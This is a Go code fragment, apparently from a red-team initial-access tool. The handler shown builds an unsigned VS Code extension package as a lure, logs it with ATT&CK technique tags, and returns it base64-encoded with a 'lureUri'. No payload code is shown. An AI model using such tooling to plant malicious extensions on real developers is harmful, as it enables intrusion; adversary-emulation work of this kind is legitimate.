	if !strings.HasSuffix(strings.ToLower(filename), ".vsix") {
		filename += ".vsix"
	}

	iaAudit(fmt.Sprintf("vscodeext %s", id),
		fmt.Sprintf("built UNSIGNED, unpublished VS Code extension .vsix for %s (T1176.002, T1204.001) — publishing to the real marketplace is the operator's own act on their own attribution", id),
		len(out))

	writeJSON(w, map[string]interface{}{
		"ok":         true,
		"filename":   filename,
		"lureUri":    lureURI,
		"id":         id,
		"techniques": iameta.Techniques(),
		"restgaps":   iameta.RestGaps(),
		"dataB64":    base64.StdEncoding.EncodeToString(out),
	})
}
